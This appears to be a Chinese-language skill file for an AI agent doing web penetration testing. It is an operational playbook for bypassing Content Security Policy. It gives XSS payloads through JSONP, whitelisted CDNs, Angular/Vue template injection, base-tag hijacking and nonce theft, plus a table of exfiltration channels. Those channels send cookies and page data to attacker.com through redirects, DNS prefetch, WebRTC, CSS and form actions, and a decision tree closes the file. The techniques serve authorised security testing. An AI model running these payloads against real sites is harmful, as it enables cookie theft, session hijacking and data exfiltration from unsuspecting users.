---
name: csp-bypass-advanced
description: >-
  高级 Content Security Policy 绕过——XSS 或外带被 CSP 阻断时找策略弱点用。
category: web
layer: technique
tags: [technique, web, csp, advanced]
---

# 技能：CSP 绕过 —— 高级技术

> **加载判据**：涵盖逐指令绕过技术、nonce/hash 滥用、可信 CDN 利用、在 CSP 下的数据外传，以及特定框架的绕过。

## 1. CSP 指令参考矩阵

| 指令 | 控制内容 | 默认回退 |
|---|---|---|
| `default-src` | 未显式设置的所有 `-src` 指令的回退 | 无（浏览器默认：全部允许） |
| `script-src` | JavaScript 执行 | `default-src` |
| `style-src` | CSS 加载 | `default-src` |
| `img-src` | 图片加载 | `default-src` |
| `connect-src` | XHR、fetch、WebSocket、EventSource | `default-src` |
| `frame-src` | iframe/frame 来源 | `default-src` |
| `font-src` | 字体加载 | `default-src` |
| `object-src` | `<object>`、`<embed>`、`<applet>` | `default-src` |
| `media-src` | `<audio>`、`<video>` | `default-src` |
| `base-uri` | `<base>` 元素 | **无回退** —— 缺失时不受限制 |
| `form-action` | 表单提交目标 | **无回退** —— 缺失时不受限制 |
| `frame-ancestors` | 谁可以嵌入此页面（替代 X-Frame-Options） | **无回退** —— 缺失时不受限制 |
| `report-uri` / `report-to` | 违规报告发送位置 | 不适用 |
| `navigate-to` | 导航目标（浏览器支持有限） | **无回退** |

**关键洞察**：`base-uri`、`form-action` 和 `frame-ancestors` 不会回退到 `default-src`。它们的缺失始终是一个潜在的绕过向量。
## 2. 按指令划分的绕过技术

### 2.1 `script-src 'self'`

应用只允许来自自身源的脚本。绕过向量：

| 向量 | 技术 |
|---|---|
| JSONP 端点 | `<script src="/api/jsonp?callback=alert(1)//"></script>` —— JSONP 将 callback 作为 JS 回显 |
| 上传的 JS 文件 | 上传 `.js` 文件（如头像上传接受任意扩展名）→ `<script src="/uploads/evil.js"></script>` |
| DOM XSS sink | 在现有同源 JS 中寻找 DOM sink（innerHTML、eval、document.write）—— 通过 URL fragment/参数注入 |
| Angular/Vue 模板注入 | 若框架从 `'self'` 加载，注入模板表达式：`{{constructor.constructor('alert(1)')()}}` |
| Service Worker | 从同源注册 SW → 拦截并修改响应 |
| 路径混淆 | `<script src="/user-content/;/legit.js">` —— 服务器因路径解析返回用户内容，但 URL 匹配 `'self'` |

### 2.2 带 CDN 白名单的 `script-src`

```
script-src 'self' *.googleapis.com *.gstatic.com cdn.jsdelivr.net
```

| 白名单 CDN | 绕过 |
|---|---|
| `cdnjs.cloudflare.com` | 通过 CDNJS 托管任意 JS（寻找带 callback/eval 的库）：`angular.js` → 模板注入 |
| `cdn.jsdelivr.net` | jsdelivr 提供任意 npm 包或 GitHub 文件：`cdn.jsdelivr.net/npm/attacker-package@1.0.0/evil.js` |
| `*.googleapis.com` | Google JSONP 端点、Google Maps callback 参数 |
| `unpkg.com` | 与 jsdelivr 相同 —— 提供任意 npm 包 |
| `*.cloudfront.net` | CloudFront 分发是共享的 —— 任意 CF 客户的 JS 都被允许 |

**技巧**：在白名单域名上搜索 JSONP 端点：`site:googleapis.com inurl:callback`

### 2.3 `script-src 'unsafe-eval'`

`eval()`、`Function()`、`setTimeout(string)`、`setInterval(string)` 全部允许。

```javascript
// 模板注入 → 在浏览器中等同于 RCE
[].constructor.constructor('alert(document.cookie)')()

// JSON.parse 不执行代码，但若结果被用于 eval 上下文：
// 应用执行：eval('var x = ' + JSON.parse(userInput))
```

### 2.4 `script-src 'nonce-xxx'`

只有带匹配 nonce 属性的脚本才会执行。

| 绕过 | 条件 |
|---|---|
| Nonce 复用 | 服务器在多个请求间或对所有用户使用相同 nonce → 可预测 |
| 通过 CRLF 注入 nonce | 响应头中的 CRLF → 注入带已知 nonce 的新 CSP 头，或注入 `<script nonce="known">` |
| 悬空标记窃取 nonce | `<img src="https://attacker.com/steal?`（未闭合）→ 含 nonce 的页面内容作为 URL 参数泄露 |
| DOM clobbering | 通过 DOM clobbering 覆盖 nonce 检查代码：`<form id="nonce"><input id="nonce" value="attacker-controlled">` |
| Script gadget | 受信任的带 nonce 脚本利用 DOM 数据创建新脚本元素 —— 注入该 DOM 数据 |

### 2.5 `script-src 'strict-dynamic'`

信任传播：已被信任的脚本创建的任何脚本也受信任，无论其来源。

| 绕过 | 技术 |
|---|---|
| `base-uri` 注入 | `<base href="https://attacker.com/">` → 相对脚本 `src` 解析到攻击者域名。受信任的父脚本加载 `./lib.js`，现在指向 `https://attacker.com/lib.js` |
| 受信任代码中的 script gadget | 寻找执行 `document.createElement('script'); s.src = location.hash.slice(1)` 的受信任脚本 → 通过 URL fragment 控制 |
| 受信任脚本中的 DOM XSS | 受信任脚本从用户可控来源读取 `innerHTML` → 注入的 `<script>` 通过 `strict-dynamic` 获得信任 |

### 2.6 Angular / Vue CSP 绕过

**Angular（带 CSP）：**
```html
<!-- 当 angular.js 在白名单中时，Angular 模板表达式绕过 script-src -->
<div ng-app ng-csp>
  {{$eval.constructor('alert(1)')()}}
</div>

<!-- Angular >= 1.6 移除了沙箱，因此更简单： -->
{{constructor.constructor('alert(1)')()}}
```

**Vue.js：**
```html
<!-- Vue 2 带运行时编译器 -->
<div id=app>{{_c.constructor('alert(1)')()}}</div>
<script src="https://whitelisted-cdn/vue.js"></script>
<script>new Vue({el:'#app'})</script>
```

### 2.7 缺失 `object-src`

若 `object-src` 未设置（回退到 `default-src`），且 `default-src` 允许某些源：

```html
<!-- 基于 Flash 的绕过（遗留，大多已修复，但旧系统上仍会出现） -->
<object data="https://attacker.com/evil.swf" type="application/x-shockwave-flash">
  <param name="AllowScriptAccess" value="always">
</object>

<!-- PDF 插件滥用 -->
<embed src="/user-upload/evil.pdf" type="application/pdf">
```

### 2.8 缺失 `base-uri`

```html
<!-- 注入 base 标签 → 所有相对 URL 解析到攻击者 -->
<base href="https://attacker.com/">

<!-- 现有脚本：<script src="/js/app.js"> -->
<!-- 现在加载：https://attacker.com/js/app.js -->
```

这会对相对脚本路径绕过 `'nonce-xxx'`、`'strict-dynamic'` 和 `script-src 'self'`。

### 2.9 缺失 `frame-ancestors`

不带 `frame-ancestors` 的 CSP → 页面可被嵌入 frame → 可进行点击劫持。

若存在 CSP，`X-Frame-Options` 头会被 `frame-ancestors` 覆盖。但若 CSP 存在却没有 `frame-ancestors`，某些浏览器会完全忽略 XFO。
## 3. meta 标签中的 CSP 与 HTTP 头中的 CSP

```html
<meta http-equiv="Content-Security-Policy" content="script-src 'self'">
```

**meta 标签的限制：**
- 不能设置 `frame-ancestors`（在 meta 中被忽略）
- 不能设置 `report-uri` / `report-to`
- 不能设置 `sandbox`
- 若通过 HTML 注入在 DOM 顺序上位于 meta 标签之前，攻击者的 meta CSP 可能被优先处理（浏览器使用第一个遇到的）
- 若页面同时有头 CSP 和 meta CSP，**两者都生效**（以最严格的为准）
## 4. 在 CSP 下的数据外传

当 `connect-src`、`img-src` 等被锁定时，替代的外传通道：

| 通道 | 阻断所需的 CSP 指令 | 技术 |
|---|---|---|
| DNS 预取 | 无（CSP 无法阻断 DNS） | `<link rel="dns-prefetch" href="//data.attacker.com">` |
| WebRTC | 无（CSP 无法阻断） | `new RTCPeerConnection({iceServers:[{urls:'stun:attacker.com'}]})` |
| `<link rel=prefetch>` | `default-src` 或 `connect-src` | 常在 CSP 中被遗漏 |
| 基于重定向 | `navigate-to`（很少设置） | `location='https://attacker.com/?'+document.cookie` |
| CSS 注入 | `style-src` | `<style>body{background:url(https://attacker.com/?data)}</style>` |
| `<a ping>` | `connect-src` | `<a ping="https://attacker.com/collect" href="#">click</a>` |
| `report-uri` 泄露 | 不适用 | 触发 CSP 违规 → 报告中包含带数据的 blocked-uri |
| 表单提交 | `form-action` | `<form action="https://attacker.com/"><button>Submit</button></form>` |

**基于 DNS 的外传几乎无法用 CSP 阻断** —— 这是最可靠的通道。
## 5. CSP 绕过决策树

```
存在 CSP？
├── 读取完整策略（响应头 + meta 标签）
│
├── 检查明显弱点
│   ├── script-src 中有 'unsafe-inline'？ → 标准 XSS 可用
│   ├── script-src 中有 'unsafe-eval'？ → eval/Function/setTimeout 绕过
│   ├── script-src 中有 * 或 data:？ → <script src="data:,alert(1)">
│   └── 某些页面完全没有 CSP 头？ → 寻找无 CSP 的页面
│
├── 检查缺失的指令
│   ├── 无 base-uri？ → <base href="https://attacker.com/"> → 劫持相对脚本
│   ├── 无 object-src？ → 基于 Flash/插件的绕过（遗留）
│   ├── 无 form-action？ → 通过表单提交外传
│   ├── 无 frame-ancestors？ → 可进行点击劫持
│   └── 无 connect-src 而回退到宽松的 default-src？ → fetch/XHR 外传
│
├── script-src 'self'？
│   ├── 在同源上寻找 JSONP 端点
│   ├── 寻找文件上传 → 上传 .js 文件
│   ├── 在现有同源脚本中寻找 DOM XSS
│   └── 寻找从 self 加载的 Angular/Vue → 模板注入
│
├── 带 CDN 白名单的 script-src？
│   ├── 在 CDN 上检查 JSONP 端点
│   ├── 检查 jsdelivr/unpkg/cdnjs → 加载攻击者可控的包
│   └── 检查 *.cloudfront.net → 共享的分发命名空间
│
├── script-src 'nonce-xxx'？
│   ├── nonce 在多个请求间复用？ → 重放
│   ├── 可用 CRLF 注入？ → 注入 nonce
│   ├── 悬空标记窃取 nonce
│   └── 受信任脚本中的 script gadget
│
├── script-src 'strict-dynamic'？
│   ├── 未设置 base-uri？ → <base> 劫持
│   ├── 受信任脚本中有 DOM XSS？ → 继承信任
│   └── 从 DOM 数据创建动态脚本的 script gadget
│
└── 所有脚本执行都被阻断？
    ├── 悬空标记注入 → 无需 JS 外传（见 ../dangling-markup-injection/SKILL.md）
    ├── DNS 预取外传
    ├── WebRTC 外传
    ├── 用 CSS 注入提取数据
    └── 表单 action 外传
```## 6. 技巧笔记 —— AI 模型常遗漏之处

1. **`default-src 'self'` 不会限制 `base-uri` 或 `form-action`** —— 它们没有回退。这是第一位的 CSP 错误。
2. **`strict-dynamic` 忽略白名单**：当存在 `strict-dynamic` 时，基于主机的白名单和 `'self'` 在脚本加载中被忽略。只有 nonce/hash 和信任传播起作用。
3. **多个 CSP 会叠加**：若同时存在 `Content-Security-Policy` 头和 `<meta>` CSP，浏览器会同时执行两者 —— 有效策略是交集（最严格）。
4. **`Content-Security-Policy-Report-Only`** 不强制执行 —— 只报告。检查头名称是否正确。
5. **nonce 长度很重要**：nonce 应有 ≥128 位熵。短或可预测的 nonce 可被暴力破解或猜出。
6. **`report-uri` 信息泄露**：发送到 `report-uri` 的 CSP 违规报告包含 `blocked-uri`、`source-file`、`line-number` —— 这会把内部 URL、脚本路径和页面结构泄露给控制报告端点的人。
7. **`script-src` 中的 `data:`**：`script-src 'self' data:` 允许 `<script src="data:text/javascript,alert(1)">` —— 琐碎的绕过，但在真实 CSP 中很常见。
